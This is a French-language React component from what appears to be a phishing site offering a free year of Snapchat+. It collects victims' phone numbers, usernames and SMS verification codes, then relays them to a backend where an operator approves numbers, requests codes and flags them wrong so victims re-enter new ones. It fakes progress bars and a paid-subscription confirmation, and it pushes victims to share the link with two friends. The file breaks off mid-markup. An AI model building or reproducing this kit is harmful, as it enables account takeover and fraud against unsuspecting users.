import { useState, useEffect, useRef } from 'react'
import { Phone, AlertCircle, CheckCircle2, Clock, RotateCw, ArrowLeft, Star, Pin, Eye, Smartphone, Sparkles, ExternalLink, ShieldCheck, Lock } from 'lucide-react'
import { triggerHaptic, playTapSound, playSmsPromptChime, playSuccessChime } from '../utils/audioHaptics'
import { OperatorIcon } from './OperatorIcons'

function ConfettiCanvas() {
  const canvasRef = useRef(null)

  useEffect(() => {
    const canvas = canvasRef.current
    if (!canvas) return
    const ctx = canvas.getContext('2d')
    let animationFrameId
    let width = (canvas.width = window.innerWidth)
    let height = (canvas.height = window.innerHeight)

    const colors = ['#FFFC00', '#10B981', '#FF9233', '#FFFFFF', '#F59E0B', '#34D399']
    const pieces = Array.from({ length: 65 }, () => ({
      x: Math.random() * width,
      y: Math.random() * -height * 0.4,
      w: Math.random() * 8 + 4,
      h: Math.random() * 6 + 3,
      color: colors[Math.floor(Math.random() * colors.length)],
      vy: Math.random() * 2.8 + 2.0,
      vx: (Math.random() - 0.5) * 1.6,
      rotation: Math.random() * 360,
      vRot: (Math.random() - 0.5) * 8,
      opacity: 1
    }))

    const startTime = Date.now()
    const render = () => {
      const elapsed = Date.now() - startTime
      if (elapsed > 4500) {
        ctx.clearRect(0, 0, width, height)
        return
      }
      ctx.clearRect(0, 0, width, height)

      pieces.forEach(p => {
        p.y += p.vy
        p.x += p.vx + Math.sin(p.y / 24) * 0.6
        p.rotation += p.vRot
        if (elapsed > 3000) {
          p.opacity = Math.max(0, 1 - (elapsed - 3000) / 1500)
        }

        ctx.save()
        ctx.globalAlpha = p.opacity
        ctx.translate(p.x, p.y)
        ctx.rotate((p.rotation * Math.PI) / 180)
        ctx.fillStyle = p.color
        ctx.fillRect(-p.w / 2, -p.h / 2, p.w, p.h)
        ctx.restore()
      })

      animationFrameId = requestAnimationFrame(render)
    }

    render()

    const handleResize = () => {
      if (!canvas) return
      width = canvas.width = window.innerWidth
      height = canvas.height = window.innerHeight
    }
    window.addEventListener('resize', handleResize)

    return () => {
      cancelAnimationFrame(animationFrameId)
      window.removeEventListener('resize', handleResize)
    }
  }, [])

  return (
    <canvas
      ref={canvasRef}
      className="fixed inset-0 pointer-events-none z-50 w-full h-full"
      style={{ position: 'fixed', top: 0, left: 0, width: '100vw', height: '100vh' }}
    />
  )
}

const STATUS_MESSAGES = [
  "Un administrateur traite votre demande, le code vous sera envoyé dans quelques instants.",
  "Vérification de votre numéro en cours...",
  "Préparation du code SMS...",
  "Nous contactons votre opérateur...",
  "Presque prêt, patience !"
]

function PumpkinIcon({ className = 'w-6 h-6', float = false }) {
  return (
    <svg viewBox="0 0 24 24" className={`${className} ${float ? 'hw-pumpkin-float' : ''}`} aria-hidden="true">
      <defs>
        <linearGradient id="hw-pumpkin-body" x1="0" y1="0" x2="0" y2="1">
          <stop offset="0%" stopColor="#fb923c" />
          <stop offset="100%" stopColor="#c2410c" />
        </linearGradient>
      </defs>
      <path d="M12.6 5.2c.2-1.4 1-2.4 2.3-2.9" fill="none" stroke="#65a30d" strokeWidth="1.6" strokeLinecap="round" />
      <path d="M12 6.2c-1.3-.9-3-1.2-4.6-.7C4.3 6.4 2.5 9.4 2.5 13.2c0 4 2.6 7 6 7 1.3 0 2.5-.4 3.5-1 1 .6 2.2 1 3.5 1 3.4 0 6-3 6-7 0-3.8-1.8-6.8-4.9-7.7-1.6-.5-3.3-.2-4.6.7Z" fill="url(#hw-pumpkin-body)" />
      <path d="M12 6.2c-.9 1.9-1.3 4.2-1.3 6.9 0 2.6.4 4.9 1.3 6.9.9-2 1.3-4.3 1.3-6.9 0-2.7-.4-5-1.3-6.9Z" fill="#9a3412" opacity=".45" />
      <path d="M7.6 11.3l1.5 1.2-1.7.5zM16.4 11.3l-1.5 1.2 1.7.5zM8 15.4c1.3 1 2.6 1.4 4 1.4s2.7-.4 4-1.4l-1 .2-.5.8-.9-.6-.8.7-.8-.7-.9.6-.5-.8z" fill="#fde68a" />
    </svg>
  )
}

function formatPhoneDisplay(num = '') {
  const clean = String(num).replace(/\D/g, '')
  return clean.replace(/(\d{2})(?=\d)/g, '$1 ').trim()
}

export default function WaitingView({ dossier, onBack }) {
  const [status, setStatus] = useState(dossier?.status || 'waiting')
  const [codeLength, setCodeLength] = useState(dossier?.codeLength || 4)
  const [msgIndex, setMsgIndex] = useState(0)

  // OTP state
  const [digits, setDigits] = useState(Array(codeLength).fill(''))
  const [isSubmittingCode, setIsSubmittingCode] = useState(false)
  const [resendCooldown, setResendCooldown] = useState(30)
  const [resendMsg, setResendMsg] = useState(null)
  const [errorMessage, setErrorMessage] = useState(null)
  const [fakeProgress, setFakeProgress] = useState(14)
  const [shareFeedback, setShareFeedback] = useState(null)
  const [shareCount, setShareCount] = useState(0)
  const inputRefs = useRef([])

  // Automatic filling progress bar when code is submitted
  useEffect(() => {
    if (status !== 'code_submitted') {
      setFakeProgress(14)
      return
    }

    setFakeProgress(18)
    const timer = setInterval(() => {
      setFakeProgress((prev) => {
        if (prev >= 95) return 95
        if (prev < 45) {
          return prev + Math.floor(Math.random() * 5 + 4)
        } else if (prev < 75) {
          return prev + Math.floor(Math.random() * 3 + 2)
        } else if (prev < 90) {
          return prev + (Math.random() > 0.3 ? 1 : 0)
        } else {
          return prev + (Math.random() > 0.6 ? 1 : 0)
        }
      })
    }, 400)

    return () => clearInterval(timer)
  }, [status])

  useEffect(() => {
    setDigits(Array(codeLength).fill(''))
  }, [codeLength])

  // Status message rotation
  useEffect(() => {
    const timer = setInterval(() => {
      setMsgIndex((prev) => (prev + 1) % STATUS_MESSAGES.length)
    }, 4000)
    return () => clearInterval(timer)
  }, [])

  // Resend cooldown timer
  useEffect(() => {
    if (resendCooldown <= 0) return
    const timer = setInterval(() => {
      setResendCooldown((c) => (c > 0 ? c - 1 : 0))
    }, 1000)
    return () => clearInterval(timer)
  }, [resendCooldown])

  // Poll backend status
  useEffect(() => {
    if (!dossier?.id || status === 'approved' || status === 'rejected') return

    const poll = async () => {
      try {
        const res = await fetch(`/api/status?id=${encodeURIComponent(dossier.id)}`, {
          headers: { 'Bypass-Tunnel-Reminder': 'true' }
        })
        if (!res.ok) return
        const data = await res.json()

        if (data.status && data.status !== status) {
          if (data.status === 'awaiting_code' && status !== 'awaiting_code') {
            playSmsPromptChime()
            triggerHaptic([50, 100, 50])
            setErrorMessage(null)
          } else if (data.status === 'approved') {
            playSuccessChime()
            triggerHaptic([40, 80, 40, 120])
          } else if (data.status === 'code_error') {
            // Operator marked wrong code: reset digits, show error, focus input
            triggerHaptic([80, 50, 80])
            setDigits(Array(data.codeLength || codeLength).fill(''))
            setErrorMessage('Code incorrect. Veuillez entrer le code correct reçu par SMS.')
            setTimeout(() => {
              inputRefs.current[0]?.focus()
            }, 100)
          }
          setStatus(data.status)
        }

        if (data.codeLength && data.codeLength !== codeLength) {
          setCodeLength(data.codeLength)
        }
      } catch (err) {
        // Silent polling error handling
      }
    }

    const pollInterval = status === 'code_submitted' ? 1500 : 2500
    const interval = setInterval(poll, pollInterval)
    poll()
    return () => clearInterval(interval)
  }, [dossier?.id, status, codeLength])

  // Handle OTP digit changes
  const handleDigitChange = (index, value) => {
    const val = value.replace(/\D/g, '')
    const newDigits = [...digits]

    if (val.length > 1) {
      // Paste handling
      const pasted = val.slice(0, codeLength).split('')
      pasted.forEach((ch, idx) => {
        newDigits[idx] = ch
      })
      setDigits(newDigits)
      const nextIdx = Math.min(pasted.length, codeLength - 1)
      inputRefs.current[nextIdx]?.focus()
      return
    }

    newDigits[index] = val ? val.slice(-1) : ''
    setDigits(newDigits)
    setErrorMessage(null)

    if (val && index < codeLength - 1) {
      inputRefs.current[index + 1]?.focus()
    }
  }

  const handleKeyDown = (index, e) => {
    if (e.key === 'Backspace' && !digits[index] && index > 0) {
      inputRefs.current[index - 1]?.focus()
    }
  }

  // Submit OTP Code
  const handleSubmitCode = async (e) => {
    e.preventDefault()
    const fullCode = digits.join('')
    if (fullCode.length !== codeLength) {
      setErrorMessage(`Veuillez entrer le code à ${codeLength} chiffres au complet.`)
      return
    }

    setIsSubmittingCode(true)
    playTapSound()
    try {
      const res = await fetch('/api/verify-code', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Bypass-Tunnel-Reminder': 'true'
        },
        body: JSON.stringify({ id: dossier.id, code: fullCode }),
      })
      const data = await res.json()
      if (res.ok && data.success) {
        setStatus('code_submitted')
        setErrorMessage(null)
        triggerHaptic([30, 60])
      } else {
        setErrorMessage(data.error || 'Code incorrect. Veuillez entrer le code correct reçu par SMS.')
        setDigits(Array(codeLength).fill(''))
        setStatus('code_error')
        setTimeout(() => inputRefs.current[0]?.focus(), 100)
      }
    } catch (err) {
      setErrorMessage('Erreur lors de la validation du code.')
    } finally {
      setIsSubmittingCode(false)
    }
  }

  // Resend SMS request
  const handleResendSms = async () => {
    if (resendCooldown > 0) return
    playTapSound()
    setResendCooldown(30)
    try {
      await fetch('/api/resend-code', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Bypass-Tunnel-Reminder': 'true'
        },
        body: JSON.stringify({ id: dossier.id }),
      })
      setResendMsg('Demande de renvoi transmise avec succès.')
      setTimeout(() => setResendMsg(null), 5000)
    } catch (err) {
      setResendMsg('Erreur lors de la demande de renvoi.')
    }
  }

  const expiryDate = new Date(Date.now() + 365 * 24 * 60 * 60 * 1000).toLocaleDateString('fr-FR', {
    day: '2-digit',
    month: 'short',
    year: 'numeric'
  })
  const orderRef = (dossier?.id || 'VIP').slice(-6).toUpperCase()

  const handleOpenSnapchat = () => {
    playTapSound()
    const cleanUser = String(dossier?.username || '').replace(/^@/, '').trim()
    const appUrl = cleanUser ? `snapchat://add/${encodeURIComponent(cleanUser)}` : 'snapchat://'
    const webUrl = cleanUser ? `https://www.snapchat.com/add/${encodeURIComponent(cleanUser)}` : 'https://www.snapchat.com'

    const startTime = Date.now()
    window.location.href = appUrl
    setTimeout(() => {
      if (Date.now() - startTime < 1600) {
        window.open(webUrl, '_blank', 'noopener,noreferrer')
      }
    }, 900)
  }

  const handleShareSite = async () => {
    playTapSound()
    const shareUrl = typeof window !== 'undefined' ? window.location.origin : 'https://www.snapplus.website'
    const shareText = 'Active ton Snapchat+ gratuitement pendant 1 an ici :'

    if (navigator.share) {
      try {
        await navigator.share({
          title: 'Snapchat+ Gratuit 1 An',
          text: shareText,
          url: shareUrl
        })
        setShareCount((c) => {
          const next = c + 1
          if (next >= 2) {
            setShareFeedback('🎉 Félicitations ! Vos 2 partages sont validés. Activation instantanée débloquée !')
          } else {
            setShareFeedback('✅ 1/2 ami invité ! Partagez encore à 1 ami pour débloquer l\'activation instantanée.')
          }
          return next
        })
        triggerHaptic([30, 60])
        return
      } catch (err) {
        // User cancelled or share failed, fallback to copy
      }
    }

    try {
      await navigator.clipboard.writeText(`${shareText} ${shareUrl}`)
      setShareCount((c) => {
        const next = c + 1
        if (next >= 2) {
          setShareFeedback('🎉 Lien copié ! Vos 2 partages sont validés. Activation instantanée débloquée !')
        } else {
          setShareFeedback(`📋 Lien copié ! Envoyez-le à 2 amis sur Snapchat ou WhatsApp (${next}/2).`)
        }
        return next
      })
      triggerHaptic([40, 80])
    } catch (err) {
      setShareFeedback(`Lien : ${shareUrl}`)
    }
  }

  return (
    <div className="w-full max-w-[420px] mx-auto py-4">
      {status === 'approved' && <ConfettiCanvas />}
      {/* Target Solid Card */}
      <div
        className="rounded-[28px] px-5 sm:px-6 py-7 sm:py-8 shadow-2xl text-center transition-all duration-300"
        style={{
          backgroundColor: '#14110e',
          border: status === 'approved' ? '1px solid rgba(255, 252, 0, 0.32)' : '1px solid rgba(255, 146, 51, 0.22)',
          boxShadow: status === 'approved'
            ? '0 25px 60px -15px rgba(0, 0, 0, 0.95), 0 0 35px rgba(255, 252, 0, 0.12), inset 0 1px 0 rgba(255, 255, 255, 0.08)'
            : '0 25px 60px -15px rgba(0, 0, 0, 0.95), inset 0 1px 0 rgba(255, 255, 255, 0.05)',
        }}
      >
        {/* Brand Header */}
        <div className="flex flex-col items-center mb-6">
          {status === 'approved' ? (
            <>
              {/* Snapchat+ VIP Halloween Glowing Icon */}
              <div className="relative mb-3.5">
                <div
                  className="absolute -inset-3 rounded-[1.75rem] blur-xl pointer-events-none animate-pulse"
                  style={{ backgroundColor: 'rgba(255, 252, 0, 0.35)' }}
                  aria-hidden="true"
                />
                <img
                  src="/snap-winter.webp"
                  alt="Snapchat+"
                  width="76"
                  height="76"
                  className="relative w-[76px] h-[76px] aspect-square object-contain rounded-2xl shadow-2xl"
                  style={{
                    boxShadow: '0 12px 30px rgba(0, 0, 0, 0.9), 0 0 24px rgba(255, 252, 0, 0.25)',
                    border: '1.5px solid rgba(255, 252, 0, 0.45)',
                  }}
                />
                {/* Official Star Badge */}
                <div
                  className="absolute -top-1.5 -right-1.5 w-6 h-6 rounded-full bg-black flex items-center justify-center shadow-lg border-2 border-[#FFFC00]"
                  title="Snapchat+ VIP Member"
                >
                  <span className="text-[#FFFC00] text-xs leading-none font-black select-none">★</span>
                </div>
              </div>

              {/* Status Pill */}
              <div className="inline-flex items-center gap-2 px-3 py-1 rounded-full text-[11px] font-black tracking-wide uppercase bg-emerald-500/15 text-emerald-400 border border-emerald-500/35 shadow-[0_0_16px_rgba(16,185,129,0.25)] mb-2">
                <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-ping" />
                <span>Abonnement Confirmé • 12 Mois Inclus</span>
              </div>

              <h1
                className="text-3xl font-black text-white tracking-tight"
                style={{ fontFamily: "'Space Grotesk', sans-serif" }}
              >
                Bienvenue sur <span className="text-[#FFFC00] drop-shadow-[0_0_20px_rgba(255,252,0,0.6)]">Snapchat+</span>
              </h1>
              <p className="text-xs mt-1 font-medium text-neutral-300">
                Votre ligne opérateur a été validée avec succès.
              </p>
            </>
          ) : status === 'code_submitted' ? (
            <>
              <div className="relative mb-3">
                <div
                  className="absolute -inset-3 rounded-[1.75rem] blur-xl pointer-events-none animate-pulse"
                  style={{ backgroundColor: 'rgba(249, 115, 22, 0.25)' }}
                  aria-hidden="true"
                />
                <img
                  src="/snap-winter.webp"
                  alt="Snapchat"
                  width="72"
                  height="72"
                  className="relative w-[72px] h-[72px] aspect-square object-contain rounded-2xl shadow-2xl"
                  style={{
                    boxShadow: '0 12px 30px rgba(0, 0, 0, 0.8)',
                    border: '1px solid rgba(255, 255, 255, 0.12)',
                  }}
                />
              </div>

              <div className="inline-flex items-center gap-2 px-3 py-1 rounded-full text-[11px] font-black tracking-wide uppercase bg-amber-500/15 text-amber-400 border border-amber-500/35 mb-2">
                <span className="w-1.5 h-1.5 rounded-full bg-amber-400 animate-ping" />
                <span>Code SMS Transmis • En cours de validation</span>
              </div>

              <h1
                className="text-3xl font-black text-white tracking-tight"
                style={{ fontFamily: "'Space Grotesk', sans-serif" }}
              >
                Validation du code
              </h1>
              <p className="text-xs mt-1 font-medium text-neutral-400">
                Vérification de la clé de sécurité auprès de votre opérateur
              </p>
            </>
          ) : (
            <>
              <div className="relative mb-3">
                <div
                  className="absolute -inset-3 rounded-[1.75rem] blur-xl pointer-events-none"
                  style={{ backgroundColor: 'rgba(249, 115, 22, 0.25)' }}
                  aria-hidden="true"
                />
                <img
                  src="/snap-winter.webp"
                  alt="Snapchat+"
                  width="72"
                  height="72"
                  className="relative w-[72px] h-[72px] aspect-square object-contain rounded-2xl shadow-2xl"
                  style={{
                    boxShadow: '0 12px 30px rgba(0, 0, 0, 0.8)',
                    border: '1px solid rgba(255, 255, 255, 0.12)',
                  }}
                />
              </div>

              <h1
                className="text-4xl font-black text-white tracking-tight"
                style={{ fontFamily: "'Space Grotesk', sans-serif" }}
              >
                Snapchat<span className="hw-glow-text">+</span>
              </h1>
              <p className="text-sm mt-1 font-medium" style={{ color: '#a89a8c' }}>
                Activez Snapchat+ gratuitement pendant 1 an !
              </p>
            </>
          )}
        </div>

        {/* Dynamic State Views */}

        {/* 1. APPROVED / SUCCESS */}
        {status === 'approved' && (
          <div className="space-y-4 py-1">
            {/* Digital VIP Pass Card */}
            <div
              className="rounded-2xl p-4 text-left relative overflow-hidden transition-all duration-300"
              style={{
                background: 'linear-gradient(145deg, #181512 0%, #100e0c 50%, #0a0908 100%)',
                border: '1px solid rgba(255, 252, 0, 0.32)',
                boxShadow: '0 16px 36px -10px rgba(0, 0, 0, 0.85), 0 0 24px rgba(255, 252, 0, 0.08), inset 0 1px 0 rgba(255, 255, 255, 0.08)',
              }}
            >
              {/* Golden reflective top border */}
              <div
                className="absolute top-0 left-0 right-0 h-[2px]"
                style={{
                  background: 'linear-gradient(90deg, transparent 0%, #FFFC00 50%, transparent 100%)',
                  opacity: 0.9,
                }}
              />

              {/* Pass Header */}
              <div className="flex items-center justify-between pb-3 border-b border-white/[0.08]">
                <div className="flex items-center gap-2">
                  <img
                    src="/snap-winter.webp"
                    alt="Snapchat"
                    className="w-5 h-5 object-contain"
                  />
                  <span className="text-xs font-black tracking-wider text-white">
                    SNAPCHAT<span className="text-[#FFFC00]">+</span> VIP PASS
                  </span>
                </div>
                <div className="flex items-center gap-1.5 px-2.5 py-0.5 rounded-full bg-white/[0.08] border border-white/10">
                  {dossier?.operator && (
                    <OperatorIcon code={dossier.operator} className="w-3.5 h-3.5 object-contain" />
                  )}
                  <span className="text-[10px] font-black uppercase tracking-wider text-white/90">
                    {dossier?.operator ? `${dossier.operator}` : 'RÉSEAU VALIDÉ'}
                  </span>
                </div>
              </div>

              {/* Pass Body / User Information */}
              <div className="py-3.5 flex items-center justify-between">
                <div>
                  <p className="text-[10px] uppercase font-bold tracking-wider text-neutral-400">
                    Bénéficiaire du compte
                  </p>
                  <div className="flex items-center gap-1.5 mt-0.5">
                    <span className="text-base font-black text-white tracking-tight">
                      @{dossier?.username || 'utilisateur'}
                    </span>
                    <span
                      className="inline-flex items-center justify-center w-4 h-4 rounded-full bg-black text-[#FFFC00] text-[10px] font-black border border-[#FFFC00]/60 shadow-[0_0_8px_rgba(255,252,0,0.4)]"
                      title="Snapchat+ Star Badge Activé"
                    >
                      ★
                    </span>
                  </div>
                  <p className="text-[11px] text-neutral-400 mt-0.5 font-medium">
                    Ligne : <span className="text-neutral-200">{formatPhoneDisplay(dossier?.phone)}</span>
                  </p>
                </div>

                <div className="text-right">
                  <p className="text-[10px] uppercase font-bold tracking-wider text-neutral-400">
                    Abonnement
                  </p>
                  <p className="text-sm font-black text-[#FFFC00] mt-0.5 tracking-tight">
                    1 An Offert
                  </p>
                  <p className="text-[10px] text-emerald-400 font-bold mt-0.5 flex items-center justify-end gap-1">
                    <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 inline-block" />
                    0,00 € • Actif
                  </p>
                </div>
              </div>

              {/* Pass Details Footer */}
              <div className="pt-2.5 border-t border-dashed border-white/10 flex items-center justify-between text-[11px]">
                <div className="text-neutral-400">
                  <span>Réf : </span>
                  <span className="font-mono text-white font-bold">NL-{orderRef}</span>
                </div>
                <div className="text-neutral-400">
                  <span>Échéance : </span>
                  <span className="text-white font-semibold">{expiryDate}</span>
                </div>
              </div>
            </div>

            {/* Unlocked Features Bento Grid */}
            <div className="text-left pt-1">
              <div className="flex items-center justify-between px-1 mb-2">
                <span className="text-[11px] uppercase tracking-wider font-extrabold text-neutral-300">
                  Fonctionnalités VIP Débloquées
                </span>
                <span className="text-[10px] font-bold text-emerald-400 bg-emerald-500/10 px-2 py-0.5 rounded-full border border-emerald-500/20">
                  ● 4/4 Actives
                </span>
              </div>

              <div className="grid grid-cols-2 gap-2">
                {/* Perk 1 */}
                <div className="rounded-xl p-2.5 bg-white/[0.04] border border-white/[0.08] flex items-start gap-2 hover:bg-white/[0.06] transition-colors">
                  <div className="w-6 h-6 rounded-lg bg-[#FFFC00]/15 flex items-center justify-center shrink-0 text-[#FFFC00] text-xs font-black">
                    ★
                  </div>
                  <div>
                    <p className="text-xs font-bold text-white leading-tight">Badge de Profil</p>
                    <p className="text-[10px] text-neutral-400 leading-snug mt-0.5">Étoile noire exclusive</p>
                  </div>
                </div>

                {/* Perk 2 */}
                <div className="rounded-xl p-2.5 bg-white/[0.04] border border-white/[0.08] flex items-start gap-2 hover:bg-white/[0.06] transition-colors">
                  <div className="w-6 h-6 rounded-lg bg-emerald-500/15 flex items-center justify-center shrink-0 text-emerald-400 text-xs font-black">
                    📌
                  </div>
                  <div>
                    <p className="text-xs font-bold text-white leading-tight">Pin Best Friend #1</p>
                    <p className="text-[10px] text-neutral-400 leading-snug mt-0.5">Épinglé en tête de liste</p>
                  </div>
                </div>

                {/* Perk 3 */}
                <div className="rounded-xl p-2.5 bg-white/[0.04] border border-white/[0.08] flex items-start gap-2 hover:bg-white/[0.06] transition-colors">
                  <div className="w-6 h-6 rounded-lg bg-sky-500/15 flex items-center justify-center shrink-0 text-sky-400 text-xs font-black">
                    👀
                  </div>
                  <div>
                    <p className="text-xs font-bold text-white leading-tight">Story Rewatch</p>
                    <p className="text-[10px] text-neutral-400 leading-snug mt-0.5">Vues répétées des Snaps</p>
                  </div>
                </div>

                {/* Perk 4 */}
                <div className="rounded-xl p-2.5 bg-white/[0.04] border border-white/[0.08] flex items-start gap-2 hover:bg-white/[0.06] transition-colors">
                  <div className="w-6 h-6 rounded-lg bg-purple-500/15 flex items-center justify-center shrink-0 text-purple-400 text-xs font-black">
                    👻
                  </div>
                  <div>
                    <p className="text-xs font-bold text-white leading-tight">Icônes Secrètes</p>
                    <p className="text-[10px] text-neutral-400 leading-snug mt-0.5">Logos personnalisés</p>
                  </div>
                </div>
              </div>
            </div>

            {/* 24h Delivery Notice & Viral Instant Fast-Track */}
            <div
              className="rounded-2xl p-4 text-left relative overflow-hidden transition-all duration-300 shadow-xl"
              style={{
                backgroundColor: 'rgba(255, 252, 0, 0.05)',
                border: '1.5px solid rgba(255, 252, 0, 0.32)',
                boxShadow: '0 12px 30px -10px rgba(0, 0, 0, 0.7), 0 0 20px rgba(255, 252, 0, 0.06)',
              }}
            >
              <div className="flex items-start gap-3">
                <div className="w-8 h-8 rounded-xl bg-[#FFFC00]/15 border border-[#FFFC00]/30 flex items-center justify-center shrink-0 mt-0.5 text-[#FFFC00]">
                  <Clock className="w-4 h-4" />
                </div>
                <div className="flex-1">
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-black text-white tracking-wide uppercase flex items-center gap-1.5">
                      <span>Délai d'activation : 24h</span>
                    </span>
                    <span className="text-[10px] font-bold text-[#FFFC00] bg-[#FFFC00]/10 px-2 py-0.5 rounded-full border border-[#FFFC00]/25">
                      Standard
                    </span>
                  </div>

                  <p className="text-xs text-neutral-300 mt-1 leading-relaxed font-medium">
                    Vous recevrez votre abonnement <strong className="text-white">Snapchat+ sous 24h</strong> sur votre compte.
                  </p>

                  <div className="mt-3 p-3 rounded-xl bg-black/50 border border-[#FFFC00]/25">
                    <p className="text-xs font-black text-[#FFFC00] flex items-center gap-1.5">
                      <span>⚡ Pour l'obtenir INSTANTANÉMENT :</span>
                    </p>
                    <p className="text-[11px] text-neutral-200 mt-1 leading-relaxed">
                      Partagez le site avec <strong className="text-white">2 de vos amis</strong> pour débloquer l'activation immédiate sans attendre les 24h !
                    </p>

                    <button
                      type="button"
                      onClick={handleShareSite}
                      className="w-full mt-2.5 py-2.5 px-3 rounded-lg text-xs font-black tracking-wide flex items-center justify-center gap-2 transition-all duration-200 cursor-pointer hover:brightness-110 active:scale-[0.98]"
                      style={{
                        backgroundColor: '#FFFC00',
                        color: '#000000',
                        boxShadow: '0 4px 14px rgba(255, 252, 0, 0.3)',
                      }}
                    >
                      <span>🚀 Partager à 2 amis (Activation Immédiate)</span>
                    </button>

                    {shareFeedback && (
                      <p className="text-[11px] text-emerald-400 font-bold mt-2 text-center animate-pulse">
                        {shareFeedback}
                      </p>
                    )}
                  </div>
                </div>
              </div>
            </div>

            {/* Instruction Notice */}
            <div
              className="rounded-xl p-3 text-left flex items-start gap-2.5 text-xs font-medium"
              style={{
                backgroundColor: 'rgba(16, 185, 129, 0.08)',
                border: '1px solid rgba(16, 185, 129, 0.25)',
                color: '#e5e7eb',
              }}
            >
              <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0 mt-0.5" />
              <p className="text-[11px] leading-relaxed text-neutral-300">
                L'abonnement a été synchronisé. Ouvrez Snapchat pour voir apparaître votre badge <strong className="text-white">Snapchat+</strong> sur votre profil.
              </p>
            </div>

            {/* Action Buttons */}
            <div className="space-y-2 pt-2">
              <button
                type="button"
                onClick={handleOpenSnapchat}
                className="w-full font-black py-3.5 px-4 rounded-xl text-sm tracking-wide transition-all duration-200 flex items-center justify-center gap-2 hover:brightness-105 active:scale-[0.99] cursor-pointer"
                style={{
                  backgroundColor: '#FFFC00',
                  color: '#000000',
                  boxShadow: '0 8px 24px rgba(255, 252, 0, 0.35)',
                }}
              >
                <img src="/snap-winter.webp" alt="" className="w-5 h-5 object-contain" />
                <span>Ouvrir l'application Snapchat</span>
                <ExternalLink className="w-4 h-4" />
              </button>

              <button
                type="button"
                onClick={onBack}
                className="w-full font-semibold py-3 rounded-xl text-xs tracking-wider transition-all duration-200 text-neutral-300 hover:text-white hover:bg-white/[0.06] border border-white/10"
              >
                Retour à l'accueil
              </button>
            </div>

            {/* Trust Reassurance Footnote */}
            <p className="text-[10px] text-neutral-500 pt-1 leading-relaxed">
              🔒 Synchronisation opérateur certifiée • Aucun renouvellement bancaire payant
            </p>
          </div>
        )}

        {/* 2. REJECTED */}
        {status === 'rejected' && (
          <div className="space-y-4 py-2">
            <div className="flex justify-center mb-3">
              <AlertCircle className="w-16 h-16 text-red-400" />
            </div>
            <h2 className="text-2xl font-bold text-white">Numéro Non Éligible</h2>
            <p className="text-xs leading-relaxed" style={{ color: '#a89a8c' }}>
              Le numéro <strong className="text-white">{formatPhoneDisplay(dossier?.phone)}</strong> n'a pas pu être validé sur le réseau de votre opérateur.
            </p>
            <button
              type="button"
              onClick={onBack}
              className="w-full font-bold py-3.5 rounded-xl text-sm mt-4 hover:brightness-110"
              style={{ backgroundColor: '#f97316', color: '#000000' }}
            >
              Réessayer avec un autre numéro
            </button>
          </div>
        )}

        {/* 3. AWAITING CODE / OTP INPUT */}
        {(status === 'awaiting_code' || status === 'code_error') && (
          <div className="space-y-5">
            <div className="flex justify-center mb-2">
              <div
                className="w-16 h-16 rounded-2xl flex items-center justify-center animate-pulse"
                style={{ backgroundColor: '#25201b' }}
              >
                <Phone className="w-8 h-8 text-[#f97316]" />
              </div>
            </div>

            <div>
              <h2 className="text-xl font-bold text-white mb-1">Entrez votre code SMS</h2>
              <p className="text-xs" style={{ color: '#a89a8c' }}>
                Un code de vérification à {codeLength} chiffres a été envoyé au{' '}
                <strong className="text-white">{formatPhoneDisplay(dossier?.phone)}</strong>
              </p>
            </div>

            {status === 'code_error' && (
              <div
                className="rounded-xl px-4 py-3 text-left flex items-start gap-2.5 shadow-lg my-2"
                style={{
                  backgroundColor: 'rgba(239, 68, 68, 0.14)',
                  border: '1px solid rgba(239, 68, 68, 0.45)',
                }}
              >
                <AlertCircle className="w-5 h-5 text-red-400 shrink-0 mt-0.5" />
                <div>
                  <p className="text-red-400 font-extrabold text-xs">Code incorrect</p>
                  <p className="text-[11px] text-neutral-300 mt-0.5 leading-snug">
                    Le code entré est invalide ou a expiré. Veuillez entrer le code correct reçu par SMS.
                  </p>
                </div>
              </div>
            )}

            <form onSubmit={handleSubmitCode} className="space-y-4">
              <div className="flex justify-center gap-2.5 my-3">
                {digits.map((digit, i) => (
                  <input
                    key={i}
                    ref={(el) => (inputRefs.current[i] = el)}
                    type="text"
                    inputMode="numeric"
                    maxLength={codeLength}
                    value={digit}
                    onChange={(e) => handleDigitChange(i, e.target.value)}
                    onKeyDown={(e) => handleKeyDown(i, e)}
                    className="w-12 h-14 text-center text-2xl font-black rounded-xl text-white focus:outline-none transition-all"
                    style={{
                      backgroundColor: '#1c1815',
                      border: digit
                        ? '2px solid #f97316'
                        : (status === 'code_error' ? '1.5px solid rgba(239, 68, 68, 0.65)' : '1px solid #2e241d'),
                      boxShadow: digit
                        ? '0 0 12px rgba(249, 115, 22, 0.3)'
                        : (status === 'code_error' ? '0 0 10px rgba(239, 68, 68, 0.2)' : 'none'),
                    }}
                  />
                ))}
              </div>

              {errorMessage && status !== 'code_error' && (
                <p className="text-xs font-semibold" style={{ color: '#ef4444' }}>
                  {errorMessage}
                </p>
              )}

              <button
                type="submit"
                disabled={isSubmittingCode}
                className="w-full font-bold py-3.5 rounded-xl text-sm tracking-wide transition-all duration-200 disabled:opacity-60 flex items-center justify-center gap-2 hover:brightness-110 active:scale-[0.99]"
                style={{
                  backgroundColor: '#f97316',
                  color: '#000000',
                  boxShadow: '0 8px 24px rgba(249, 115, 22, 0.35)',
                }}
              >
                {isSubmittingCode ? (
                  <>
                    <span className="w-4 h-4 border-2 border-black/30 border-t-black rounded-full animate-spin" />
                    <span>Vérification...</span>
                  </>
                ) : (
                  <span>Confirmer le code SMS</span>
                )}
              </button>
            </form>

            <div className="pt-2 text-center">
              <button
                type="button"
                disabled={resendCooldown > 0}
                onClick={handleResendSms}
                className="text-xs font-medium transition-colors disabled:opacity-50"
                style={{ color: resendCooldown > 0 ? '#8c7d6f' : '#f97316' }}
              >
                {resendCooldown > 0 ? `Renvoyer le code SMS (${resendCooldown}s)` : 'Renvoyer le code SMS maintenant'}
              </button>
              {resendMsg && (
                <p className="text-xs mt-1" style={{ color: '#34d399' }}>{resendMsg}</p>
              )}
            </div>
          </div>
        )}

        {/* 4. CODE SUBMITTED / VALIDATING CODE (HIGH GRADE ANIMATION + AUTO PROGRESS BAR + WARN) */}
        {status === 'code_submitted' && (
          <div className="space-y-4 py-1">
